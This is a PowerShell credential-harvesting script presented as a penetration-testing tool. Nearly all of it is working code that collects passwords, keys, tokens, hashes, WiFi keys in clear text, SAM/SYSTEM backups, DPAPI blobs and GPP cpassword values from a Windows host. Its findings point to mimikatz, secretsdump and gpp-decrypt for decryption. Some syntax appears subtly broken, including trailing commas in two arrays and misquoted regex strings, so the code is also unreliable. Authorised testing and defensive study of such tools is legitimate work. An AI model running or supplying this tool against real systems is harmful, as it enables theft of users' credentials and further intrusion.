#Requires -Version 5.1
<#
.SYNOPSIS
    Windows Credential Hunter - For authorised penetration testing only.

.DESCRIPTION
    Searches the Windows filesystem, registry, environment, and common application
    locations for exposed credentials, password hashes, and sensitive configuration.

.PARAMETER Output
    Path to write results (default: stdout)

.PARAMETER Format
    Output format: text, json, csv (default: text)

.PARAMETER Fast
    Skip slow recursive filesystem search

.PARAMETER NoColor
    Disable coloured output

.EXAMPLE
    .\cred_hunter.ps1
    .\cred_hunter.ps1 -Format json -Output results.json
    .\cred_hunter.ps1 -Fast -NoColor
#>

[CmdletBinding()]
param(
    [string]$Output,
    [ValidateSet("text","json","csv")]
    [string]$Format = "text",
    [switch]$Fast,
    [switch]$NoColor
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "SilentlyContinue"

# ── Colour helpers ─────────────────────────────────────────────────────────────
function Write-Color {
    param([string]$Text, [string]$Color = "White")
    if ($NoColor -or $Output) { Write-Host $Text } 
    else { Write-Host $Text -ForegroundColor $Color }
}

function Write-Banner  { Write-Color $args[0] "Cyan" }
function Write-Section { Write-Color $args[0] "Yellow" }
function Write-Finding { Write-Color $args[0] "Red" }
function Write-Info    { Write-Color $args[0] "Gray" }
function Write-OK      { Write-Color $args[0] "Green" }

# ── Globals ────────────────────────────────────────────────────────────────────
$IsAdmin   = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$Findings  = [System.Collections.Generic.List[PSCustomObject]]::new()
$Skipped   = [System.Collections.Generic.List[string]]::new()
$StartTime = Get-Date

function Add-Finding {
    param(
        [string]$Category,
        [string]$Source,
        [string]$Detail,
        [ValidateSet("Critical","High","Medium","Low")]
        [string]$Severity = "Medium"
    )
    $Findings.Add([PSCustomObject]@{
        Category  = $Category
        Source    = $Source
        Detail    = $Detail.Substring(0, [Math]::Min($Detail.Length, 200))
        Severity  = $Severity
        Timestamp = (Get-Date -Format "yyyy-MM-dd HH:mm:ss")
    })
}

# ── Regex patterns ─────────────────────────────────────────────────────────────
$Patterns = @{
    "Generic Password"    = '(?i)pass(?:word|wd|phrase)?\s*[=:]\s*["\x27]?([^\s"\']{4,})'
    "Generic Secret"      = '(?i)secret\s*[=:]\s*["\x27]?([^\s"\']{4,})'
    "API Key"             = '(?i)(?:api[_-]?key|apikey)\s*[=:]\s*["\x27]?([A-Za-z0-9_\-]{16,})'
    "Token"               = '(?i)(?:auth[_-]?token|bearer|access[_-]?token)\s*[=:]\s*["\x27]?([A-Za-z0-9_\-\.]{16,})'
    "AWS Access Key"      = 'AKIA[0-9A-Z]{16}'
    "AWS Secret Key"      = '(?i)aws[_-]?secret[_-]?(?:access[_-]?)?key\s*[=:]\s*["\x27]?([A-Za-z0-9/+=]{40})'
    "Private Key Header"  = '-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----'
    "Connection String"   = '(?i)(?:jdbc|mysql|postgresql|mongodb|redis|mssql|Server=)[^\s"\'<>]{8,}'
    "Basic Auth URL"      = 'https?://[^:@\s]+:[^@\s]+@[^\s]+'
    "NTLM Hash"           = '[a-fA-F0-9]{32}:[a-fA-F0-9]{32}'
    "Hash MD5"            = '\b[a-fA-F0-9]{32}\b'
    "Hash SHA1"           = '\b[a-fA-F0-9]{40}\b'
    "Hash SHA256"         = '\b[a-fA-F0-9]{64}\b'
    "Net Use Password"    = '(?i)net use .+ /user:.+ \S+'
    "RunAs Password"      = '(?i)runas.+/password[:\s]+\S+'
}

$SearchExtensions = @(
    "*.conf","*.cfg","*.config","*.ini","*.env",
    "*.yaml","*.yml","*.toml","*.json","*.xml",
    "*.properties","*.php","*.py","*.rb","*.pl",
    "*.sh","*.bat","*.cmd","*.ps1","*.psm1","*.psd1",
    "*.txt","*.log","*.bak","*.old","*.orig","*.backup",
    "*.sql","*.key","*.pem","*.pfx","*.p12","*.rdp",
    "*.vbs","*.js","*.ts","*.java","*.cs","*.go",
    "web.config","appsettings*.json",".env","*.env.*"
)

$SearchDirs = @(
    $env:USERPROFILE,
    $env:APPDATA,
    $env:LOCALAPPDATA,
    "C:\inetpub",
    "C:\xampp",
    "C:\wamp",
    "C:\wamp64",
    "C:\Apache",
    "C:\nginx",
    "C:\Program Files",
    "C:\Program Files (x86)",
    "C:\ProgramData",
    "C:\Users\Public",
    "C:\Temp",
    "C:\Windows\Temp",
    "C:\Windows\System32\config",
    "C:\Windows\repair",
    "C:\Windows\Panther"
)

$SkipDirs = @(
    "C:\Windows\WinSxS",
    "C:\Windows\assembly",
    "C:\Windows\Microsoft.NET"
)

$MaxFileSize = 5MB

# ── Banner ─────────────────────────────────────────────────────────────────────
function Show-Banner {
    Write-Banner @"

+================================================+
|         WINDOWS CREDENTIAL HUNTER             |
|    For authorised penetration testing only    |
+================================================+
"@
    Write-Info "  Started : $($StartTime.ToString('yyyy-MM-dd HH:mm:ss'))"
    Write-Info "  User    : $env:USERDOMAIN\$env:USERNAME"
    Write-Info "  Host    : $env:COMPUTERNAME"
    Write-Info "  Admin   : $IsAdmin"
    if (-not $IsAdmin) {
        Write-Color "  [!] Running as non-admin - some checks will be limited. Re-run as Administrator for full coverage." "Yellow"
    }
    Write-Host ""
}

# ── Helpers ────────────────────────────────────────────────────────────────────
function Read-FileSafe {
    param([string]$Path)
    try {
        if (-not (Test-Path $Path -PathType Leaf)) { return $null }
        $size = (Get-Item $Path -ErrorAction Stop).Length
        if ($size -gt $MaxFileSize) { return $null }
        return Get-Content $Path -Raw -ErrorAction Stop
    } catch [UnauthorizedAccessException] {
        $Skipped.Add($Path) | Out-Null
        return $null
    } catch {
        return $null
    }
}

function Search-ContentPatterns {
    param([string]$Source, [string]$Content)
    foreach ($name in $Patterns.Keys) {
        $matches = [regex]::Matches($Content, $Patterns[$name])
        foreach ($m in $matches) {
            $lineNum = ($Content.Substring(0, $m.Index) -split "`n").Count
            $sev = switch -Wildcard ($name) {
                "*Private Key*" { "Critical" }
                "*Password*"    { "High" }
                "*Secret*"      { "High" }
                "*AWS*"         { "Critical" }
                "*Token*"       { "High" }
                "*NTLM*"        { "Critical" }
                "*Net Use*"     { "High" }
                "*RunAs*"       { "High" }
                default         { "Medium" }
            }
            Add-Finding -Category $name -Source "$Source`:$lineNum" -Detail $m.Value -Severity $sev
        }
    }
}

# ── Check: Registry credentials ────────────────────────────────────────────────
function Invoke-RegistryCheck {
    Write-Section "[*] Checking registry for credentials..."

    $regPaths = @{
        # Autologon credentials
        "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" = @("DefaultPassword","AltDefaultPassword","DefaultUserName","DefaultDomainName")
        # VNC stored passwords
        "HKLM:\SOFTWARE\RealVNC\WinVNC4"                              = @("Password")
        "HKCU:\SOFTWARE\RealVNC\WinVNC4"                              = @("Password")
        "HKLM:\SOFTWARE\TightVNC\Server"                              = @("Password","ControlPassword")
        "HKLM:\SOFTWARE\ORL\WinVNC3\Default"                          = @("Password")
        # SNMP community strings
        "HKLM:\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities" = $null
        # Putty saved sessions
        "HKCU:\SOFTWARE\SimonTatham\PuTTY\Sessions"                   = $null
        # MSSQL credentials
        "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server"               = @("LoginMode")
        # AWS/cloud tools
        "HKCU:\SOFTWARE\Amazon\MFA"                                   = $null
        # WinSCP stored passwords
        "HKCU:\SOFTWARE\Martin Prikryl\WinSCP 2\Sessions"            = $null
    }

    foreach ($path in $regPaths.Keys) {
        try {
            if (-not (Test-Path $path)) { continue }
            $values = $regPaths[$path]
            if ($null -eq $values) {
                # Dump all values if no specific keys listed
                $item = Get-Item $path -ErrorAction Stop
                foreach ($val in $item.GetValueNames()) {
                    $data = $item.GetValue($val)
                    if ($data -and $val -match '(?i)(pass|pwd|secret|key|token|auth|cred)') {
                        Add-Finding -Category "Registry Credential" -Source "$path\$val" -Detail "$val = $data" -Severity "High"
                    }
                }
                # Also recurse subkeys for session-style entries
                Get-ChildItem $path -ErrorAction SilentlyContinue | ForEach-Object {
                    $sub = $_
                    foreach ($val in $sub.GetValueNames()) {
                        $data = $sub.GetValue($val)
                        if ($data -and $val -match '(?i)(pass|pwd|secret|key|token|auth|cred|host|user)') {
                            Add-Finding -Category "Registry Credential" -Source "$($sub.PSPath)\$val" -Detail "$val = $data" -Severity "High"
                        }
                    }
                }
            } else {
                $item = Get-Item $path -ErrorAction Stop
                foreach ($val in $values) {
                    try {
                        $data = $item.GetValue($val)
                        if ($data) {
                            $sev = if ($val -like "*Password*" -or $val -like "*Pass*") { "Critical" } else { "High" }
                            Add-Finding -Category "Registry Credential" -Source "$path\$val" -Detail "$val = $data" -Severity $sev
                        }
                    } catch {}
                }
            }
        } catch [UnauthorizedAccessException] {
            $Skipped.Add($path) | Out-Null
        } catch {}
    }
}

# ── Check: Unattended install files ───────────────────────────────────────────
function Invoke-UnattendCheck {
    Write-Section "[*] Checking unattended install files..."
    $unattendPaths = @(
        "C:\Windows\Panther\Unattend.xml",
        "C:\Windows\Panther\Unattended.xml",
        "C:\Windows\Panther\unattend\Unattend.xml",
        "C:\Windows\system32\sysprep\unattend.xml",
        "C:\Windows\system32\sysprep\Panther\unattend.xml",
        "C:\unattend.xml",
        "C:\autounattend.xml",
        "C:\Windows\system32\sysprep.inf",
    )
    foreach ($p in $unattendPaths) {
        $content = Read-FileSafe $p
        if ($content) {
            # Look for Password nodes
            if ($content -match '(?i)<Password>|<AdministratorPassword>|<AutoLogon>') {
                Add-Finding -Category "Unattended Install" -Source $p -Detail "Password field found in unattend file" -Severity "Critical"
            }
            Search-ContentPatterns -Source $p -Content $content
        }
    }
}

# ── Check: PowerShell history ─────────────────────────────────────────────────
function Invoke-PSHistoryCheck {
    Write-Section "[*] Checking PowerShell history..."
    $histPaths = @(
        "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
        "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    )
    # Also check all user profiles if admin
    if ($IsAdmin) {
        Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue | ForEach-Object {
            $histPaths += "$($_.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
        }
    }
    foreach ($p in $histPaths) {
        $content = Read-FileSafe $p
        if ($content) {
            foreach ($line in ($content -split "`n")) {
                if ($line -match '(?i)(pass|secret|key|token|pwd|cred|SecureString|-AsPlainText)') {
                    Add-Finding -Category "PowerShell History" -Source $p -Detail $line.Trim() -Severity "High"
                }
            }
        }
    }
}

# ── Check: Common credential files ────────────────────────────────────────────
function Invoke-CredFileCheck {
    Write-Section "[*] Checking common credential files..."
    $credFiles = @(
        # AWS
        "$env:USERPROFILE\.aws\credentials",
        "$env:USERPROFILE\.aws\config",
        # Azure
        "$env:USERPROFILE\.azure\accessTokens.json",
        "$env:USERPROFILE\.azure\azureProfile.json",
        # GCloud
        "$env:APPDATA\gcloud\credentials.db",
        "$env:APPDATA\gcloud\application_default_credentials.json",
        # Kubernetes
        "$env:USERPROFILE\.kube\config",
        # Git
        "$env:USERPROFILE\.gitconfig",
        "$env:USERPROFILE\.git-credentials",
        # SSH
        "$env:USERPROFILE\.ssh\id_rsa",
        "$env:USERPROFILE\.ssh\id_ecdsa",
        "$env:USERPROFILE\.ssh\id_ed25519",
        "$env:USERPROFILE\.ssh\config",
        # NPM / PyPI / NuGet
        "$env:USERPROFILE\.npmrc",
        "$env:USERPROFILE\.pypirc",
        "$env:APPDATA\NuGet\NuGet.Config",
        # Docker
        "$env:USERPROFILE\.docker\config.json",
        # FileZilla
        "$env:APPDATA\FileZilla\sitemanager.xml",
        "$env:APPDATA\FileZilla\recentservers.xml",
        # WinSCP
        "$env:APPDATA\WinSCP.ini",
        # MobaXterm
        "$env:APPDATA\MobaXterm\MobaXterm.ini",
        # RDP saved credentials
        "$env:USERPROFILE\Documents\Default.rdp",
        # Teams / Slack tokens
        "$env:APPDATA\Microsoft\Teams\storage.json",
        # Windows credentials backup
        "C:\Windows\repair\SAM",
        "C:\Windows\repair\SYSTEM",
        "C:\Windows\System32\config\RegBack\SAM",
        "C:\Windows\System32\config\RegBack\SYSTEM",
    )
    foreach ($p in $credFiles) {
        $content = Read-FileSafe $p
        if ($content) {
            if ($content -match 'PRIVATE KEY') {
                Add-Finding -Category "Private Key" -Source $p -Detail "Private key material found" -Severity "Critical"
            } else {
                Search-ContentPatterns -Source $p -Content $content
            }
            # Flag SAM/SYSTEM presence (accessible = misconfiguration)
            if ($p -match 'SAM|SYSTEM' -and $p -match 'repair|RegBack') {
                Add-Finding -Category "SAM/SYSTEM Backup" -Source $p `
                    -Detail "Accessible SAM/SYSTEM backup — extract NTLM hashes with secretsdump/impacket" `
                    -Severity "Critical"
            }
        }
    }
}

# ── Check: Windows Credential Manager ─────────────────────────────────────────
function Invoke-CredManagerCheck {
    Write-Section "[*] Checking Windows Credential Manager..."
    try {
        $creds = cmdkey /list 2>$null
        if ($creds) {
            foreach ($line in $creds) {
                if ($line -match '(Target|User|Type):') {
                    Add-Finding -Category "Credential Manager" -Source "cmdkey /list" -Detail $line.Trim() -Severity "Medium"
                }
            }
        }
    } catch {}

    # Check DPAPI credential files
    $dpapi_paths = @(
        "$env:LOCALAPPDATA\Microsoft\Credentials",
        "$env:APPDATA\Microsoft\Credentials",
        "$env:LOCALAPPDATA\Microsoft\Protect"
    )
    foreach ($p in $dpapi_paths) {
        if (Test-Path $p) {
            $files = Get-ChildItem $p -Force -Recurse -ErrorAction SilentlyContinue
            foreach ($f in $files) {
                if ($f.Length -gt 0) {
                    Add-Finding -Category "DPAPI Credential File" -Source $f.FullName `
                        -Detail "DPAPI blob ($($f.Length) bytes) — decrypt with mimikatz dpapi::cred" `
                        -Severity "High"
                }
            }
        }
    }
}

# ── Check: Environment variables ──────────────────────────────────────────────
function Invoke-EnvVarCheck {
    Write-Section "[*] Checking environment variables..."
    [System.Environment]::GetEnvironmentVariables() | ForEach-Object {
        foreach ($key in $_.Keys) {
            $val = $_[$key]
            if ($key -match '(?i)(pass|secret|key|token|api|pwd|auth|cred)' -and $val) {
                Add-Finding -Category "Environment Variable" -Source "Environment" -Detail "$key=$val" -Severity "High"
            }
        }
    }
}

# ── Check: IIS / web configs ──────────────────────────────────────────────────
function Invoke-IISCheck {
    Write-Section "[*] Checking IIS / web server configs..."
    $webDirs = @("C:\inetpub", "C:\xampp", "C:\wamp", "C:\wamp64", "C:\Apache", "C:\nginx", "C:\www")
    $webFiles = @("web.config","appsettings.json","appsettings.Production.json","appsettings.Development.json",
                   "connectionstrings.config","parameters.xml",".env","config.php","wp-config.php",
                   "configuration.php","settings.php","database.yml","database.php")
    foreach ($dir in $webDirs) {
        if (-not (Test-Path $dir)) { continue }
        foreach ($wf in $webFiles) {
            Get-ChildItem $dir -Filter $wf -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object {
                $content = Read-FileSafe $_.FullName
                if ($content) { Search-ContentPatterns -Source $_.FullName -Content $content }
            }
        }
    }
}

# ── Check: Scheduled tasks ────────────────────────────────────────────────────
function Invoke-ScheduledTaskCheck {
    Write-Section "[*] Checking scheduled tasks for credentials..."
    try {
        $tasks = Get-ScheduledTask -ErrorAction Stop | Where-Object { $_.Actions.Execute -ne $null }
        foreach ($task in $tasks) {
            foreach ($action in $task.Actions) {
                $cmdline = "$($action.Execute) $($action.Arguments)"
                if ($cmdline -match '(?i)(pass|secret|key|token|pwd|-p\s+\S+|/p:\S+)') {
                    Add-Finding -Category "Scheduled Task Credential" `
                        -Source "Task: $($task.TaskName)" `
                        -Detail $cmdline.Trim() `
                        -Severity "High"
                }
            }
        }
    } catch {}

    # Also check XML task files directly
    $taskDirs = @(
        "C:\Windows\System32\Tasks",
        "C:\Windows\SysWOW64\Tasks"
    )
    foreach ($td in $taskDirs) {
        Get-ChildItem $td -Recurse -Filter "*.xml" -ErrorAction SilentlyContinue | ForEach-Object {
            $content = Read-FileSafe $_.FullName
            if ($content) { Search-ContentPatterns -Source $_.FullName -Content $content }
        }
    }
}

# ── Check: WIFI passwords ──────────────────────────────────────────────────────
function Invoke-WifiCheck {
    Write-Section "[*] Extracting saved WiFi passwords..."
    try {
        $profiles = netsh wlan show profiles 2>$null | Select-String "All User Profile" | ForEach-Object {
            ($_ -split ":")[1].Trim()
        }
        foreach ($profile in $profiles) {
            $details = netsh wlan show profile name="$profile" key=clear 2>$null
            $keyLine = $details | Select-String "Key Content"
            if ($keyLine) {
                $password = ($keyLine -split ":")[1].Trim()
                Add-Finding -Category "WiFi Password" -Source "netsh wlan" `
                    -Detail "SSID: $profile | Password: $password" `
                    -Severity "High"
            }
        }
    } catch {}
}

# ── Check: Browser saved passwords (paths) ────────────────────────────────────
function Invoke-BrowserCheck {
    Write-Section "[*] Checking browser credential stores..."
    $browserPaths = @{
        "Chrome"         = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
        "Edge"           = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data"
        "Brave"          = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Login Data"
        "Firefox Logins" = "$env:APPDATA\Mozilla\Firefox\Profiles"
        "Opera"          = "$env:APPDATA\Opera Software\Opera Stable\Login Data"
    }
    foreach ($browser in $browserPaths.Keys) {
        $p = $browserPaths[$browser]
        if (Test-Path $p) {
            $size = if (Test-Path $p -PathType Leaf) { (Get-Item $p).Length } else { "dir" }
            Add-Finding -Category "Browser Credential DB" -Source $p `
                -Detail "$browser credential store present ($size bytes) — extract with a tool such as SharpWeb or HackBrowserData" `
                -Severity "High"
        }
    }
}

# ── Check: Group Policy Preferences (MS14-025) ────────────────────────────────
function Invoke-GPPCheck {
    Write-Section "[*] Checking Group Policy Preferences for cpassword (MS14-025)..."
    $sysvol = "\\$env:USERDNSDOMAIN\SYSVOL"
    if (Test-Path $sysvol) {
        $gppFiles = Get-ChildItem $sysvol -Recurse -Include "Groups.xml","Services.xml","Scheduledtasks.xml","DataSources.xml","Printers.xml","Drives.xml" -ErrorAction SilentlyContinue
        foreach ($f in $gppFiles) {
            $content = Read-FileSafe $f.FullName
            if ($content -and $content -match 'cpassword') {
                $cpass = [regex]::Match($content, 'cpassword="([^"]+)"').Groups[1].Value
                Add-Finding -Category "GPP cpassword (MS14-025)" -Source $f.FullName `
                    -Detail "cpassword found: $cpass — decrypt with gpp-decrypt" `
                    -Severity "Critical"
            }
        }
    } else {
        Write-Info "  [-] SYSVOL not accessible (domain not joined or no connectivity)"
    }
}

# ── Check: Recursive filesystem ────────────────────────────────────────────────
function Invoke-RecursiveSearch {
    Write-Section "[*] Recursive filesystem credential search..."
    foreach ($baseDir in $SearchDirs) {
        if (-not (Test-Path $baseDir -ErrorAction SilentlyContinue)) { continue }
        foreach ($ext in $SearchExtensions) {
            try {
                Get-ChildItem $baseDir -Filter $ext -Recurse -Force -ErrorAction SilentlyContinue |
                Where-Object {
                    $_.PSIsContainer -eq $false -and
                    $_.FullName -notmatch ($SkipDirs -join '|') -and
                    $_.Length -lt $MaxFileSize -and
                    $_.Length -gt 0
                } | ForEach-Object {
                    $content = Read-FileSafe $_.FullName
                    if ($content) {
                        Search-ContentPatterns -Source $_.FullName -Content $content
                    }
                }
            } catch {}
        }
    }
}

# ── Output ─────────────────────────────────────────────────────────────────────
$SeverityOrder = @{ Critical = 0; High = 1; Medium = 2; Low = 3 }
$SeverityColor = @{ Critical = "Red"; High = "Yellow"; Medium = "Cyan"; Low = "Gray" }

function Show-Results {
    $total = $Findings.Count
    $crit  = ($Findings | Where-Object Severity -eq "Critical").Count
    Write-Host ""
    Write-Host ("=" * 60) -ForegroundColor White
    Write-Host "  RESULTS — $total findings ($crit critical) across $(($Findings | Select-Object -ExpandProperty Category -Unique).Count) categories" -ForegroundColor White
    Write-Host ("=" * 60) -ForegroundColor White

    $grouped = $Findings | Group-Object Category | Sort-Object {
        $minSev = ($_.Group | ForEach-Object { $SeverityOrder[$_.Severity] } | Measure-Object -Minimum).Minimum
        $minSev
    }

    foreach ($group in $grouped) {
        $worstSev = ($group.Group | ForEach-Object { $SeverityOrder[$_.Severity] } | Measure-Object -Minimum).Minimum
        $worstName = ($SeverityOrder.GetEnumerator() | Where-Object Value -eq $worstSev).Key
        $color = $SeverityColor[$worstName]
        Write-Host ""
        Write-Host "$($group.Name) [$worstName] ($($group.Count) finding$(if($group.Count -ne 1){'s'}))" -ForegroundColor $color
        Write-Host ("-" * 60) -ForegroundColor DarkGray
        foreach ($f in $group.Group | Select-Object -First 50) {
            Write-Host "  [$($f.Severity)] " -ForegroundColor $SeverityColor[$f.Severity] -NoNewline
            Write-Host $f.Source -ForegroundColor Green
            Write-Host "         $($f.Detail.Substring(0, [Math]::Min($f.Detail.Length, 120)))"
        }
        if ($group.Count -gt 50) {
            Write-Host "  ... and $($group.Count - 50) more" -ForegroundColor DarkGray
        }
    }
    if ($Skipped.Count -gt 0) {
        Write-Host ""
        Write-Host ("-" * 60) -ForegroundColor DarkGray
        Write-Host "  Skipped $($Skipped.Count) path(s) — access denied (re-run as Administrator for full coverage)" -ForegroundColor DarkGray
    }
}

function Export-Json {
    @{
        meta = @{
            tool      = "cred_hunter.ps1"
            timestamp = (Get-Date -Format "yyyy-MM-dd HH:mm:ss")
            user      = "$env:USERDOMAIN\$env:USERNAME"
            hostname  = $env:COMPUTERNAME
            as_admin  = $IsAdmin
        }
        findings = $Findings
        skipped  = $Skipped
    } | ConvertTo-Json -Depth 5
}

function Export-Csv {
    $Findings | ConvertTo-Csv -NoTypeInformation
}

# ── Main ───────────────────────────────────────────────────────────────────────
Show-Banner

Invoke-RegistryCheck
Invoke-UnattendCheck
Invoke-PSHistoryCheck
Invoke-CredFileCheck
Invoke-CredManagerCheck
Invoke-EnvVarCheck
Invoke-IISCheck
Invoke-ScheduledTaskCheck
Invoke-WifiCheck
Invoke-BrowserCheck
Invoke-GPPCheck

if (-not $Fast) {
    Invoke-RecursiveSearch
} else {
    Write-Color "[!] Skipping recursive filesystem search (--Fast mode)" "Yellow"
}

# ── Output ─────────────────────────────────────────────────────────────────────
switch ($Format) {
    "json" {
        $out = Export-Json
        if ($Output) { $out | Out-File $Output -Encoding UTF8 }
        else          { $out }
    }
    "csv" {
        $out = Export-Csv
        if ($Output) { $out | Out-File $Output -Encoding UTF8 }
        else          { $out }
    }
    default {
        Show-Results
        if ($Output) {
            # Write markdown-style text to file
            $Findings | ForEach-Object { "[$($_.Severity)] $($_.Category) | $($_.Source) | $($_.Detail)" } |
                Out-File $Output -Encoding UTF8
            Write-Host "`n[+] Results written to $Output"
        }
    }
}

$elapsed = (Get-Date) - $StartTime
Write-Host ""
Write-OK "[+] Done in $([math]::Round($elapsed.TotalSeconds, 1))s — $($Findings.Count) findings ($( ($Findings | Where-Object Severity -eq 'Critical').Count ) critical) | $($Skipped.Count) paths skipped"
